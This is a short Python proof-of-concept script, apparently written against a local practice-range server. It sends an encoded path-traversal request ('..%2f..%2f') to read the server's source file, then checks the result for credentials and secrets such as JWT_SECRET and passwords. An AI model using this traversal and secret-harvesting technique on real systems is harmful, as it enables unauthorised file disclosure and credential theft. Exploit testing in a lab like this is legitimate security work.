import http.client, json, os

HOST, PORT = "127.0.0.1", 8890

def get(path):
    c = http.client.HTTPConnection(HOST, PORT, timeout=10)
    c.request("GET", path)
    r = c.getresponse(); raw = r.read(); c.close()
    return r.status, raw

st, raw = get("/media/..%2f..%2frange_server.py")
print("status", st, "rawlen", len(raw))
try:
    j = json.loads(raw)
    content = j.get("content", "")
    print("reported bytes", j.get("bytes"), "actual content len", len(content))
    print("has USERS:", "USERS" in content)
    print("has password:", "password" in content)
    print("has S3cr3t:", "S3cr3t" in content)
    print("has JWT_SECRET:", "JWT_SECRET" in content)
    print("has range-demo-secret:", "range-demo-secret" in content)
    # show tail
    print("---- TAIL 600 ----")
    print(content[-600:])
except Exception as e:
    print("err", e, raw[:200])

print("\n==== local path resolution ====")
p = os.path.normpath(os.path.join(r"D:\Artex\tools\range\files\media", "../../range_server.py"))
print("resolved", p, "exists", os.path.exists(p), "size", os.path.getsize(p) if os.path.exists(p) else None)
